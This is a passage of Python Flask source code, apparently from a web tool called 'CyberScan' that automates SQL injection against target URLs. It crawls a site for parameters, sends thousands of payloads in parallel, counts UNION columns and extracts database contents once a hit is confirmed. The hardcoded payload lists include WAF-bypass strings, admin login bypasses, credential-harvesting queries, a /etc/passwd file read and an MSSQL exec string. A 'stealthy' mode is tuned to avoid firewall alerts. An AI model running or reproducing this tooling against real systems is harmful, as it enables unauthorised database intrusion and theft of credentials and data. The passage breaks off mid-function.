        from urllib.parse import urlparse as _up
        parsed = _up(url)
        base_params = dict(parse_qsl(parsed.query))
        if post_body:
            base_params.update(dict(parse_qsl(post_body)))

        # Configure payload list and parallel thread workers based on scan mode
        if mode == "aggressive":
            payload_list = SQL_PAYLOADS
            max_workers = 300
            scan_desc = "Aggressive Mode Scan (full 7,000+ payload library, maximum speed)"
        else:
            payload_list = SQL_PAYLOADS_FAST
            max_workers = 35  # Moderate rate to avoid triggering firewall/WAF alerts
            scan_desc = "Normal Mode Scan (stealthy 700+ payload library, rate-controlled)"

        # ── Crawl to discover additional endpoints & params ──────────────────
        yield f"data: {json.dumps({'status': 'progress', 'message': '[*] Crawling target to discover injectable endpoints...'})}\n\n"
        try:
            from modules.crawler import crawl_and_discover
            crawler_data = crawl_and_discover(url, max_depth=2, proxies=proxies)
            ep_params = dict(crawler_data.get("endpoint_params") or {})
            ep_forms  = list(crawler_data.get("endpoint_forms") or [])
            yield f"data: {json.dumps({'status': 'progress', 'message': f'[+] Crawler found {len(ep_params)} endpoint(s) with params, {len(ep_forms)} form(s).'})}\n\n"
        except Exception:
            ep_params, ep_forms = {}, []
            yield f"data: {json.dumps({'status': 'progress', 'message': '[!] Crawler failed — testing supplied URL/param only.'})}\n\n"

        # Ensure the user-supplied URL+param is always in the test set
        if base_params or param:
            ep_params[url] = list(base_params.keys()) if base_params else (([param] if param else ["id"]))
        if not ep_params:
            ep_params[url] = [param] if param else ["id"]

        params_to_test = []  # list of (url, param, base_params, method)
        for ep_url, ep_plist in list(ep_params.items())[:30]:
            base = {p: "test" for p in ep_plist}
            for ep_p in ep_plist:
                params_to_test.append((ep_url, ep_p, base, "GET"))
        for form in ep_forms[:20]:
            action = form.get("action", url)
            fm     = form.get("method", "get").upper()
            inputs = form.get("inputs", [])
            base_f = {i: "test" for i in inputs}
            for inp in inputs:
                params_to_test.append((action, inp, base_f, fm))

        total_combos = len(params_to_test) * len(payload_list)
        yield f"data: {json.dumps({'status': 'progress', 'message': f'[*] Launching {scan_desc} — {len(payload_list)} payloads × {len(params_to_test)} param(s) = {total_combos} tests...'})}\n\n"

        tested = 0
        hits   = 0
        confirmed_combos = set()  # early-exit per (url, param, method)
        all_findings = []
        col_finder_result = None
        BATCH_SIZE = 100

        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            for (ep_url, ep_p, ep_base, ep_m) in params_to_test:
                combo = (ep_url, ep_p, ep_m)
                if combo in confirmed_combos:
                    continue

                yield f"data: {json.dumps({'status': 'progress', 'message': f'[*] Scanning endpoint: {ep_url} [{ep_m}] | Param: {ep_p}...'})}\n\n"

                # Split payload list into chunks of BATCH_SIZE for parallel testing with early exit
                for idx in range(0, len(payload_list), BATCH_SIZE):
                    if combo in confirmed_combos:
                        break

                    batch = payload_list[idx : idx + BATCH_SIZE]
                    future_map = {}
                    for pl in batch:
                        fut = executor.submit(
                            check_sql_injection_advanced,
                            ep_url, ep_p, pl,
                            method=ep_m, base_params=ep_base, proxies=proxies
                        )
                        future_map[fut] = pl

                    for future in as_completed(future_map):
                        pl = future_map[future]
                        tested += 1
                        try:
                            res = future.result()
                            if res and combo not in confirmed_combos:
                                confirmed_combos.add(combo)
                                hits += 1
                                all_findings.append(res)
                                yield f"data: {json.dumps({'status': 'hit', **res})}\n\n"

                                # ── Auto column finding and UNION confirmed extraction on hit ──
                                yield f"data: {json.dumps({'status': 'progress', 'message': f'[+] SQLi Confirmed! Initiating automated UNION column detection on {ep_p}...'})}\n\n"
                                try:
                                    col_res = _advanced_col_finder(ep_url, ep_p, ep_m, ep_base, proxies)
                                    if col_res and col_res.get("col_count", 0) > 0:
                                        col_finder_result = col_res
                                        cc = col_res["col_count"]
                                        yield f"data: {json.dumps({'status': 'progress', 'message': f'[✓] Columns Found: target query has {cc} columns!'})}\n\n"

                                        # Run UNION-confirmed data exfiltration
                                        yield f"data: {json.dumps({'status': 'progress', 'message': '[*] Attempting confirmed database exfiltration...'})}\n\n"
                                        union_results = run_union_confirmed_scan(ep_url, ep_p, method=ep_m, base_params=ep_base, proxies=proxies)
                                        for ur in union_results:
                                            all_findings.append(ur)
                                            yield f"data: {json.dumps({'status': 'hit', **ur})}\n\n"
                                        yield f"data: {json.dumps({'status': 'progress', 'message': f'[✓] Exfiltrated {len(union_results)} database attributes successfully.'})}\n\n"
                                    else:
                                        yield f"data: {json.dumps({'status': 'progress', 'message': '[-] Column count detection returned no visible slots.'})}\n\n"
                                except Exception as ex:
                                    yield f"data: {json.dumps({'status': 'progress', 'message': f'[!] Extraction error: {str(ex)}'})}\n\n"
                        except Exception:
                            pass

        # ── Group findings by category for frontend report ──
        results_by_category = {}
        for item in all_findings:
            pt = str(item.get("payload_type", "Error")).upper()
            pv = str(item.get("payload", "")).upper()
            
            if "UNION" in pt:
                cat = "Union"
            elif "BOOLEAN" in pt:
                cat = "Boolean"
            elif "TIME" in pt:
                cat = "Time"
            elif "OOB" in pt:
                cat = "OOB"
            elif "ERROR" in pt:
                cat = "Error"
            elif "BYPASS" in pv or "/**/" in pv:
                cat = "WAF-Bypass"
            elif "ADMIN" in pv or "OR '1'='1" in pv:
                cat = "Admin-Finder"
            else:
                cat = "Error"
                
            if cat not in results_by_category:
                results_by_category[cat] = []
            results_by_category[cat].append({
                "payload": item.get("payload", ""),
                "desc": item.get("description", "") or item.get("payload_type", "Injection Probe"),
                "severity": item.get("severity", "HIGH"),
                "evidence": item.get("error_message", "") or item.get("evidence_snippet", "") or "Vulnerability verified",
                "snippet": item.get("evidence_snippet", ""),
                "db_type": item.get("db_type", "Unknown"),
                "next_step": "Confirm vulnerability with standard tools or execute specific commands to access database."
            })

        yield f"data: {json.dumps({
            'status': 'completed',
            'total_hits': hits,
            'tested': tested,
            'url': url,
            'param': param,
            'results_by_category': results_by_category,
            'col_finder': col_finder_result,
            'message': 'Auto scan complete.'
        })}\n\n"

    return Response(generate(), mimetype="text/event-stream")

@app.route("/api/sql/exec_payload", methods=["POST"])
def api_sql_exec_payload():
    if "user" not in session:
        return jsonify({"error": "Not authenticated"}), 401
    data       = request.get_json(force=True) or {}
    url        = str(data.get("url", "")).strip()
    param      = str(data.get("param", "")).strip()
    method     = str(data.get("method", "GET")).upper()
    payload    = str(data.get("payload", ""))
    headers_ex = data.get("headers") or {}
    post_body  = str(data.get("post_body", ""))

    if not url:
        return jsonify({"error": "URL required"}), 400
    if not url.startswith("http"):
        url = "http://" + url

    is_safe, msg = is_safe_target(url)
    if not is_safe:
        return jsonify({"error": f"SSRF: {msg}"}), 400

    from urllib.parse import urlparse, parse_qsl
    from modules.sql_injection_scanner import _send_request, SQL_ERRORS
    proxies     = get_proxies()
    parsed      = urlparse(url)
    base_params = dict(parse_qsl(parsed.query))
    if post_body:
        base_params.update(dict(parse_qsl(post_body)))
    if not param and base_params:
        param = list(base_params.keys())[0]
    if not param:
        param = "id"

    inj_params = base_params.copy()
    inj_params[param] = str(inj_params.get(param, "1")) + payload

    hdrs = {
        "User-Agent": "Mozilla/5.0 CyberScan/6.0",
        "Accept": "text/html,*/*;q=0.8",
        "Referer": url,
    }
    if isinstance(headers_ex, dict):
        hdrs.update(headers_ex)

    t0 = _time.perf_counter()
    resp = _send_request(url, method, inj_params, hdrs, proxies, timeout=12, retries=1)
    elapsed = _time.perf_counter() - t0

    if resp is None:
        return jsonify({
            "status_code": 0, "response_size": 0,
            "response_time": round(elapsed, 2),
            "time_based_blind": elapsed >= 3.5,
            "detected_db": None, "error_snippet": None,
        })

    html_lower = resp.text.lower()
    detected_db = None
    error_snippet = None
    for db, sigs in SQL_ERRORS.items():
        for sig in sigs:
            if sig in html_lower:
                detected_db = db
                idx = html_lower.find(sig)
                error_snippet = resp.text[max(0,idx-30):idx+120]
                break
        if detected_db:
            break

    return jsonify({
        "status_code":    resp.status_code,
        "response_size":  len(resp.text),
        "response_time":  round(elapsed, 2),
        "time_based_blind": elapsed >= 3.5,
        "detected_db":    detected_db,
        "error_snippet":  error_snippet,
    })


@app.route("/api/sql/rogue_crawl", methods=["POST"])
def api_sql_rogue_crawl():
    if "user" not in session:
        return jsonify({"error": "Not authenticated"}), 401
    data = request.get_json(force=True) or {}
    url  = str(data.get("url", "")).strip()
    if not url:
        return jsonify({"error": "URL required"}), 400
    if not url.startswith("http"):
        url = "http://" + url
    is_safe, msg = is_safe_target(url)
    if not is_safe:
        return jsonify({"error": f"SSRF: {msg}"}), 400
    try:
        import requests as _req
        from urllib.parse import urljoin, urlparse, parse_qsl
        hdrs = {"User-Agent": "Mozilla/5.0 CyberScan/6.0"}
        r = _req.get(url, timeout=10, verify=False, headers=hdrs)
        import re

        params_found = []
        injectable_urls = []  # URLs that already carry query params

        def _extract_from_page(html_text, base_url):
            """Extract params from URL query strings and form inputs."""
            found = []
            inj_urls = []
            base_parsed = urlparse(base_url)

            # 1. Links with query params
            for link in re.findall(r'href=["\']([^"\']+)["\']', html_text, re.I):
                full = urljoin(base_url, link)
                p = urlparse(full)
                qs = dict(parse_qsl(p.query))
                if qs:
                    found.extend(qs.keys())
                    inj_urls.append({"url": full, "params": list(qs.keys())})

            # 2. Form actions + input/select/textarea names
            for form_block in re.findall(r'<form[^>]*>(.*?)</form>', html_text, re.I | re.S):
                form_tag = re.search(r'<form([^>]*)>', form_block[:200] + html_text[:50], re.I)
                action_m = re.search(r'action=["\']([^"\']*)["\']', form_block[:200], re.I)
                method_m = re.search(r'method=["\']([^"\']*)["\']', form_block[:200], re.I)
                action = urljoin(base_url, action_m.group(1).strip()) if action_m else base_url
                method = (method_m.group(1).strip().upper() if method_m else "GET")

                field_names = re.findall(
                    r'<(?:input|select|textarea)[^>]+name=["\']([^"\']+)["\']',
                    form_block, re.I
                )
                if field_names:
                    found.extend(field_names)
                    inj_urls.append({"url": action, "params": field_names, "method": method})

            return found, inj_urls

        found, inj_urls = _extract_from_page(r.text, url)
        params_found.extend(found)
        injectable_urls.extend(inj_urls)

        # Also crawl one level of internal links (same domain)
        base_domain = urlparse(url).netloc
        internal_links = set()
        for link in re.findall(r'href=["\']([^"\']+)["\']', r.text, re.I):
            full = urljoin(url, link)
            if urlparse(full).netloc == base_domain and full != url:
                internal_links.add(full)

        for ilink in list(internal_links)[:8]:  # cap at 8 to avoid slowness
            try:
                r2 = _req.get(ilink, timeout=6, verify=False, headers=hdrs)
                f2, u2 = _extract_from_page(r2.text, ilink)
                params_found.extend(f2)
                injectable_urls.extend(u2)
            except Exception:
                pass

        params_found = list(dict.fromkeys(params_found))  # dedupe, preserve order
        return jsonify({
            "params": params_found,
            "links_found": len(re.findall(r'href=["\']([^"\']+)["\']', r.text, re.I)),
            "injectable_urls": injectable_urls[:20],  # top 20 for UI
        })
    except Exception as e:
        return jsonify({"error": str(e)}), 500


@app.route("/api/sql/diff_test", methods=["POST"])
def api_sql_diff_test():
    if "user" not in session:
        return jsonify({"error": "Not authenticated"}), 401
    data   = request.get_json(force=True) or {}
    url    = str(data.get("url", "")).strip()
    param  = str(data.get("param", "")).strip()
    method = str(data.get("method", "GET")).upper()
    if not url:
        return jsonify({"error": "URL required"}), 400
    if not url.startswith("http"):
        url = "http://" + url
    is_safe, msg = is_safe_target(url)
    if not is_safe:
        return jsonify({"error": f"SSRF: {msg}"}), 400
    from urllib.parse import urlparse, parse_qsl
    from modules.sql_injection_scanner import _send_request
    proxies     = get_proxies()
    parsed      = urlparse(url)
    base_params = dict(parse_qsl(parsed.query))
    if not param and base_params:
        param = list(base_params.keys())[0]
    if not param:
        param = "id"
    hdrs = {"User-Agent": "Mozilla/5.0 CyberScan/6.0"}
    true_p  = base_params.copy(); true_p[param]  = str(true_p.get(param,"1")) + "' OR '1'='1'-- -"
    false_p = base_params.copy(); false_p[param] = str(false_p.get(param,"1")) + "' AND '1'='2'-- -"
    r_base  = _send_request(url, method, base_params, hdrs, proxies, 10)
    r_true  = _send_request(url, method, true_p,  hdrs, proxies, 10)
    r_false = _send_request(url, method, false_p, hdrs, proxies, 10)
    if not (r_base and r_true and r_false):
        return jsonify({"error": "One or more requests failed"}), 500
    diff_true  = abs(len(r_true.text)  - len(r_base.text))
    diff_false = abs(len(r_false.text) - len(r_base.text))
    boolean_vuln = diff_true > 20 and diff_false > diff_true * 0.5
    return jsonify({
        "baseline_size": len(r_base.text),
        "true_size":     len(r_true.text),
        "false_size":    len(r_false.text),
        "diff_true":     diff_true,
        "diff_false":    diff_false,
        "boolean_vuln":  boolean_vuln,
    })


def _advanced_col_finder(url, param, method, base_params, proxies):
    """
    Smart UNION column counter. Returns dict:
      col_count, visible_cols, method_used,
      extraction_payload, table_payload, db_payload, version_payload,
      string_cols (list of 0-based indices that reflect strings)
    """
    from modules.sql_injection_scanner import _send_request, SQL_ERRORS
    hdrs = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) CyberScan/6.0",
        "Accept": "text/html,*/*;q=0.8",
    }

    # ── Step 1: get baseline ─────────────────────────────────────────────────
    r_base = _send_request(url, method, base_params, hdrs, proxies, 8)
    baseline_text = r_base.text if r_base else ""
    baseline_len  = len(baseline_text)

    def _is_valid_union(resp):
        """True if response looks like a successful UNION (no SQL error, 200 OK, size changed)."""
        if not resp or resp.status_code not in (200, 301, 302):
            return False
        rt = resp.text.lower()
        for errs in SQL_ERRORS.values():
            for e in errs:
                if "syntax error" in e and e in rt:
                    return False
        if "syntax error" in rt or "column count" in rt:
            return False
        return True

    col_count   = 0
    method_used = "UNION NULL probe"

    # ── Step 2: UNION NULL probe (1-30 cols) ─────────────────────────────────
    for n in range(1, 31):
        nulls = ",".join(["NULL"] * n)
        probe = f"' UNION SELECT {nulls}-- -"
        test_p = base_params.copy()
        test_p[param] = str(test_p.get(param, "")) + probe
        r = _send_request(url, method, test_p, hdrs, proxies, 8)
        if _is_valid_union(r):
            # Extra sanity: size should differ from error-only baseline
            if abs(len(r.text) - baseline_len) > 20 or n == 1:
                col_count = n
                break

    # ── Step 3: ORDER BY fallback (if UNION failed) ───────────────────────────
    if col_count == 0:
        method_used = "ORDER BY binary search"
        lo, hi = 1, 30
        last_ok = 0
        while lo <= hi:
            mid = (lo + hi) // 2
            probe = f"' ORDER BY {mid}-- -"
            test_p = base_params.copy()
            test_p[param] = str(test_p.get(param, "")) + probe
            r = _send_request(url, method, test_p, hdrs, proxies, 8)
            if r and r.status_code == 200 and "unknown column" not in r.text.lower() and "order" not in r.text.lower()[:200]:
                last_ok = mid
                lo = mid + 1
            else:
                hi = mid - 1
        col_count = last_ok

    if col_count == 0:
        return {"col_count": 0, "visible_cols": [], "method_used": "failed",
                "string_cols": [], "extraction_payload": "", "table_payload": "",
                "db_payload": "", "version_payload": "", "order_by_probe": []}

    # ── Step 4: Find which columns reflect strings ────────────────────────────
    CANARY = "KICKSCAN7x"
    string_cols = []
    cols_base = ["NULL"] * col_count
    for i in range(col_count):
        cols_test = cols_base[:]
        cols_test[i] = f"'{CANARY}'"
        probe = f"' UNION SELECT {','.join(cols_test)}-- -"
        test_p = base_params.copy()
        test_p[param] = str(test_p.get(param, "")) + probe
        r = _send_request(url, method, test_p, hdrs, proxies, 8)
        if r and CANARY in r.text:
            string_cols.append(i)

    # ── Step 5: Build smart extraction payloads ───────────────────────────────
    def _make_payload(cols_values):
        cols = ["NULL"] * col_count
        for idx, val in cols_values.items():
            if idx < col_count:
                cols[idx] = val
        return f"' UNION SELECT {','.join(cols)}-- -"

    # Pick best column for string injection (prefer first visible)
    sc = string_cols[0] if string_cols else 0
    sc2 = string_cols[1] if len(string_cols) > 1 else (sc + 1 if sc + 1 < col_count else sc)
    sc3 = string_cols[2] if len(string_cols) > 2 else (sc2 + 1 if sc2 + 1 < col_count else sc)

    extraction_payload = _make_payload({sc: "@@version", sc2: "user()", sc3: "database()"}) if col_count >= 3 else                          _make_payload({sc: "@@version", sc2: "database()"}) if col_count >= 2 else                          _make_payload({sc: "@@version"})

    table_payload = _make_payload({
        sc:  "group_concat(table_name separator ',')",
        sc2: "2",
    }) if col_count >= 2 else _make_payload({sc: "group_concat(table_name separator ',')"})
    table_payload = table_payload.replace("-- -", " FROM information_schema.tables WHERE table_schema=database()-- -")

    db_payload      = _make_payload({sc: "database()", sc2: "user()"}) if col_count >= 2 else _make_payload({sc: "database()"})
    version_payload = _make_payload({sc: "@@version"})

    return {
        "col_count":          col_count,
        "visible_cols":       len(string_cols),
        "string_cols":        string_cols,          # 0-based indices
        "method_used":        method_used,
        "extraction_payload": extraction_payload,
        "table_payload":      table_payload,
        "db_payload":         db_payload,
        "version_payload":    version_payload,
        "order_by_probe":     [] # Simplified for now to prevent JS crash
    }


@app.route("/api/sql/find_columns", methods=["POST"])
def api_sql_find_columns():
    if "user" not in session:
        return jsonify({"error": "Not authenticated"}), 401
    data   = request.get_json(force=True) or {}
    url    = str(data.get("url", "")).strip()
    param  = str(data.get("param", "")).strip()
    method = str(data.get("method", "GET")).upper()
    if not url:
        return jsonify({"error": "URL required"}), 400
    if not url.startswith("http"):
        url = "http://" + url
    is_safe, msg = is_safe_target(url)
    if not is_safe:
        return jsonify({"error": f"SSRF: {msg}"}), 400
    from urllib.parse import urlparse, parse_qsl
    proxies     = get_proxies()
    parsed      = urlparse(url)
    base_params = dict(parse_qsl(parsed.query))
    if not param and base_params:
        param = list(base_params.keys())[0]
    if not param:
        param = "id"
    result = _advanced_col_finder(url, param, method, base_params, proxies)
    return jsonify({
        "found_columns":      result["col_count"],
        "visible_cols":       result["visible_cols"],
        "string_cols":        result["string_cols"],
        "method_used":        result["method_used"],
        "extraction_payload": result["extraction_payload"],
        "table_payload":      result["table_payload"],
        "db_payload":         result["db_payload"],
        "version_payload":    result["version_payload"],
        "order_by_probe":     result.get("order_by_probe", [])
    })


@app.route("/api/sql/waf_test", methods=["POST"])
def api_sql_waf_test():
    if "user" not in session:
        return jsonify({"error": "Not authenticated"}), 401
    data   = request.get_json(force=True) or {}
    url    = str(data.get("url", "")).strip()
    param  = str(data.get("param", "")).strip()
    method = str(data.get("method", "GET")).upper()
    intensity = int(data.get("intensity", 5))
    if not url:
        return jsonify({"error": "URL required"}), 400
    if not url.startswith("http"):
        url = "http://" + url
    is_safe, msg = is_safe_target(url)
    if not is_safe:
        return jsonify({"error": f"SSRF: {msg}"}), 400
    from urllib.parse import urlparse, parse_qsl
    from modules.sql_injection_scanner import _send_request
    proxies     = get_proxies()
    parsed      = urlparse(url)
    base_params = dict(parse_qsl(parsed.query))
    if not param and base_params:
        param = list(base_params.keys())[0]
    if not param:
        param = "id"
    hdrs = {"User-Agent": "Mozilla/5.0 CyberScan/6.0"}
    waf_bypasses = [
        ("URL encoded quote",        "%27"),
        ("Double URL encoded",       "%2527"),
        ("Null byte",                "%00'"),
        ("Comment bypass",           "'/**/OR/**/1=1--"),
        ("Inline comment",           "' /*!OR*/ 1=1--"),
        ("Case variation",           "' oR '1'='1"),
        ("Whitespace sub (tab)",     "'\tOR\t1=1--"),
        ("Whitespace sub (newline)", "'\nOR\n1=1--"),
        ("Unicode space",            "'\u00a0OR\u00a01=1--"),
        ("Hex encoded",              "0x27204f5220313d31"),
    ][:intensity]
    results = []
    for name, bypass in waf_bypasses:
        test_p = base_params.copy()
        test_p[param] = str(test_p.get(param, "1")) + bypass
        r = _send_request(url, method, test_p, hdrs, proxies, 8)
        blocked = False
        if r:
            blocked = r.status_code in (403, 406, 429) or "blocked" in r.text.lower() or "waf" in r.text.lower()
        results.append({
            "name": name, 
            "payload": bypass, 
            "status": r.status_code if r else 0, 
            "verdict": "BLOCKED" if blocked else "PASSED"
        })
    
    passed_count = sum(1 for r in results if r["verdict"] == "PASSED")
    
    return jsonify({
        "results": results,
        "baseline_status": 200, # Simplified baseline
        "total": len(results),
        "passed_count": passed_count
    })


# ── FULL AUTO SCAN — parallel phase scanning, fast & stable ──────────────────
def api_sql_auto_scan():
    if "user" not in session:
        return jsonify({"error": "Not authenticated"}), 401

    data       = request.get_json(force=True) or {}
    url        = str(data.get("url", "")).strip()
    param      = str(data.get("param", "")).strip()
    method     = str(data.get("method", "GET")).upper()
    post_body  = str(data.get("post_body", ""))
    skip_time  = bool(data.get("skip_time", False))

    if not url:
        return jsonify({"error": "URL required"}), 400
    if not url.startswith("http"):
        url = "http://" + url

    is_safe, msg = is_safe_target(url)
    if not is_safe:
        return jsonify({"error": f"SSRF: {msg}"}), 400

    from urllib.parse import urlparse, parse_qsl, urljoin
    from modules.sql_injection_scanner import (
        _send_request, _sig_diff, SQL_ERRORS,
        SQL_PAYLOADS, check_sql_injection_advanced
    )
    from concurrent.futures import ThreadPoolExecutor, as_completed
    import threading

    proxies     = get_proxies()
    parsed      = urlparse(url)
    base_params = dict(parse_qsl(parsed.query))
    if post_body:
        base_params.update(dict(parse_qsl(post_body)))
    if not param and base_params:
        param = list(base_params.keys())[0]

    hdrs = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) CyberScan/6.0",
        "Accept":     "text/html,*/*;q=0.8",
        "Referer":    url,
    }

    # ── Phase 0a: Crawl target site if parameter auto-detection is needed ────
    crawled_targets = []
    if not param:
        try:
            from modules.crawler import crawl_and_discover
            crawler_data = crawl_and_discover(url, max_depth=2, proxies=proxies)
            endpoint_params = crawler_data.get("endpoint_params") or {}
            endpoint_forms = crawler_data.get("endpoint_forms") or []
            
            # Build GET targets
            for u, params in endpoint_params.items():
                bp = {p: "1" for p in params}
                for p in params:
                    crawled_targets.append({
                        "url": u,
                        "param": p,
                        "method": "GET",
                        "base_params": bp.copy()
                    })
            # Build POST targets
            for form in endpoint_forms:
                action = form.get("action") or url
                meth = form.get("method", "get").upper()
                inputs = form.get("inputs") or []
                bp = {i: "1" for i in inputs}
                for p in inputs:
                    crawled_targets.append({
                        "url": action,
                        "param": p,
                        "method": meth,
                        "base_params": bp.copy()
                    })
            # Deduplicate targets by (url, param, method)
            seen = set()
            deduped = []
            for t in crawled_targets:
                key = (t["url"], t["param"], t["method"])
                if key not in seen:
                    seen.add(key)
                    deduped.append(t)
            crawled_targets = deduped
        except Exception:
            pass

    # If no crawled targets were found, or param was explicitly given
    if param or not crawled_targets:
        crawled_targets = [{
            "url": url,
            "param": param or "id",
            "method": method,
            "base_params": base_params or ({param: "1"} if param else {"id": "1"})
        }]

    # ── Extended payload sets ─────────────────────────────────────────────────
    WAF_PAYLOADS = [
        {"type": "WAF-Bypass", "val": "%27 OR %271%27=%271",         "desc": "URL-encoded tautology"},
        {"type": "WAF-Bypass", "val": "'/**/OR/**/1=1--",            "desc": "Comment-separated OR"},
        {"type": "WAF-Bypass", "val": "' /*!OR*/ 1=1--",             "desc": "MySQL conditional comment"},
        {"type": "WAF-Bypass", "val": "' oR '1'='1",                 "desc": "Case mixed tautology"},
        {"type": "WAF-Bypass", "val": "'\tOR\t1=1--",                "desc": "Tab whitespace bypass"},
        {"type": "WAF-Bypass", "val": "'\nOR\n1=1--",                "desc": "Newline whitespace bypass"},
        {"type": "WAF-Bypass", "val": "' OR 1=1 LIMIT 1;--",         "desc": "LIMIT + semicolon bypass"},
        {"type": "WAF-Bypass", "val": "' OR (SELECT 1)=1--",         "desc": "Subquery tautology"},
        {"type": "WAF-Bypass", "val": "' OR 0x31=0x31--",            "desc": "Hex comparison bypass"},
        {"type": "WAF-Bypass", "val": "' OR CHAR(49)=CHAR(49)--",    "desc": "CHAR() function bypass"},
        {"type": "WAF-Bypass", "val": "' OR 1 LIKE 1--",             "desc": "LIKE operator bypass"},
        {"type": "WAF-Bypass", "val": "' OR 1 BETWEEN 0 AND 2--",    "desc": "BETWEEN bypass"},
        {"type": "WAF-Bypass", "val": "' OR MID(1,1,1)=1--",         "desc": "MID() function bypass"},
        {"type": "WAF-Bypass", "val": "1' AND SLEEP(0)/**/--",       "desc": "Sleep-0 comment bypass"},
        {"type": "WAF-Bypass", "val": "' UNION/*!SELECT*/NULL--",     "desc": "Comment-wrapped UNION SELECT"},
        {"type": "WAF-Bypass", "val": "' UNION%0aSELECT%0aNULL--",   "desc": "Newline-encoded UNION SELECT"},
        {"type": "WAF-Bypass", "val": "' OR 1=1--" + "-" * 20,       "desc": "Long comment tail"},
        {"type": "WAF-Bypass", "val": "';EXEC(CHAR(115)+CHAR(101)+CHAR(108)+CHAR(101)+CHAR(99)+CHAR(32)+CHAR(49))--", "desc": "MSSQL CHAR-concat exec"},
    ]
    ADMIN_PAYLOADS = [
        {"type": "Admin-Finder", "val": "admin'--",                          "desc": "Classic admin bypass"},
        {"type": "Admin-Finder", "val": "admin' #",                          "desc": "MySQL hash admin bypass"},
        {"type": "Admin-Finder", "val": "admin'/*",                          "desc": "Comment admin bypass"},
        {"type": "Admin-Finder", "val": "' OR username='admin'--",           "desc": "Username inject admin"},
        {"type": "Admin-Finder", "val": "' OR user='admin'--",               "desc": "User field admin bypass"},
        {"type": "Admin-Finder", "val": "' OR email LIKE '%admin%'--",       "desc": "Email pattern admin"},
        {"type": "Admin-Finder", "val": "admin' OR '1'='1'--",               "desc": "Admin OR tautology"},
        {"type": "Admin-Finder", "val": "' OR role='admin'--",               "desc": "Role-based admin bypass"},
        {"type": "Admin-Finder", "val": "' OR is_admin=1--",                 "desc": "Boolean admin flag"},
        {"type": "Admin-Finder", "val": "' OR level=1--",                    "desc": "Level 1 privilege bypass"},
        {"type": "Admin-Finder", "val": "' UNION SELECT 1,'admin','admin',1--", "desc": "UNION inject admin credentials"},
        {"type": "Admin-Finder", "val": "' OR (SELECT COUNT(*) FROM users WHERE is_admin=1)>0--", "desc": "Admin count subquery"},
    ]
    DBMS_COL_PAYLOADS = [
        {"type": "DBMS-Enum", "val": "' ORDER BY 1--",                       "desc": "Column count: ORDER BY 1"},
        {"type": "DBMS-Enum", "val": "' ORDER BY 2--",                       "desc": "Column count: ORDER BY 2"},
        {"type": "DBMS-Enum", "val": "' ORDER BY 3--",                       "desc": "Column count: ORDER BY 3"},
        {"type": "DBMS-Enum", "val": "' ORDER BY 5--",                       "desc": "Column count: ORDER BY 5"},
        {"type": "DBMS-Enum", "val": "' ORDER BY 10--",                      "desc": "Column count: ORDER BY 10"},
        {"type": "DBMS-Enum", "val": "' AND 1=2 UNION SELECT table_name,2 FROM information_schema.tables--",   "desc": "Table enum (2-col)"},
        {"type": "DBMS-Enum", "val": "' AND 1=2 UNION SELECT table_name,2,3 FROM information_schema.tables--", "desc": "Table enum (3-col)"},
        {"type": "DBMS-Enum", "val": "' AND 1=2 UNION SELECT column_name,table_name FROM information_schema.columns--", "desc": "Column names enum"},
        {"type": "DBMS-Enum", "val": "' AND 1=2 UNION SELECT schema_name,2 FROM information_schema.schemata--", "desc": "Schema names enum"},
        {"type": "DBMS-Enum", "val": "' AND 1=2 UNION SELECT @@version,@@datadir--", "desc": "MySQL version + datadir"},
        {"type": "DBMS-Enum", "val": "' AND 1=2 UNION SELECT version(),current_database()--", "desc": "PostgreSQL version + db"},
        {"type": "DBMS-Enum", "val": "' AND 1=2 UNION SELECT name,sqlite_version() FROM sqlite_master--", "desc": "SQLite schema enum"},
        {"type": "DBMS-Enum", "val": "' AND 1=2 UNION SELECT table_name,NULL FROM all_tables--", "desc": "Oracle table enum"},
        {"type": "DBMS-Enum", "val": "' AND 1=2 UNION SELECT name,NULL FROM sysobjects WHERE xtype='U'--", "desc": "MSSQL user table enum"},
        {"type": "DBMS-Enum", "val": "'; SELECT name FROM master..sysdatabases--", "desc": "MSSQL database list"},
        {"type": "DBMS-Enum", "val": "' AND 1=2 UNION SELECT group_concat(table_name),2 FROM information_schema.tables WHERE table_schema=database()--", "desc": "Current DB tables (MySQL concat)"},
        {"type": "DBMS-Enum", "val": "' AND 1=2 UNION SELECT group_concat(column_name),2 FROM information_schema.columns WHERE table_name='users'--", "desc": "users table column names"},
        {"type": "DBMS-Enum", "val": "' AND 1=2 UNION SELECT group_concat(username,0x3a,password),2 FROM users--", "desc": "Credential harvest (MySQL)"},
        {"type": "DBMS-Enum", "val": "' AND 1=2 UNION SELECT user(),database(),version()--", "desc": "MySQL current user+db+version"},
        {"type": "DBMS-Enum", "val": "' AND 1=2 UNION SELECT load_file('/etc/passwd'),NULL--", "desc": "MySQL file read /etc/passwd"},
    ]

    all_payloads = SQL_PAYLOADS + WAF_PAYLOADS + ADMIN_PAYLOADS + DBMS_COL_PAYLOADS

    # ── Separate time-based (slow, sequential) from fast payloads ────────────
    fast_payloads = [pl for pl in all_payloads if pl["type"] != "Time"]
    time_payloads = [] if skip_time else [pl for pl in all_payloads if pl["type"] == "Time"]

    vulnerable_target_found = False
    final_scan_data = None

    # Limit to top 8 targets to prevent timeouts
    for target_info in crawled_targets[:8]:
        target_url = target_info["url"]
        target_param = target_info["param"]
        target_method = target_info["method"]
        target_bp = target_info["base_params"]

        # Run baseline
        r_base = _send_request(target_url, target_method, target_bp, hdrs, proxies, 6)
        baseline_size   = len(r_base.text)   if r_base else 0
        baseline_status = r_base.status_code if r_base else 0

        # WAF detection
        waf_detected = False
        waf_probe_p  = target_bp.copy()
        waf_probe_p[target_param] = str(waf_probe_p.get(target_param, "1")) + "' OR 1=1--"
        r_waf = _send_request(target_url, target_method, waf_probe_p, hdrs, proxies, 6)
        if r_waf:
            if r_waf.status_code in (403, 406, 429):
                waf_detected = True
            else:
                _waf_pats = ["blocked", "firewall", "security", "waf", "mod_security", "not acceptable"]
                if any(p in r_waf.text.lower() for p in _waf_pats):
                    waf_detected = True

        # Run payloads on this target
        results_by_category = {}
        lock = threading.Lock()
        stats = {"tested": 0, "hits": 0, "skipped": len(all_payloads) - len(fast_payloads) - len(time_payloads)}

        def _run_payload_for_target(pl):
            try:
                res = check_sql_injection_advanced(
                    target_url, target_param, pl, method=target_method,
                    base_params=target_bp, proxies=proxies
                )
                waf_blocked = False
                if pl["type"] == "WAF-Bypass" and res is None:
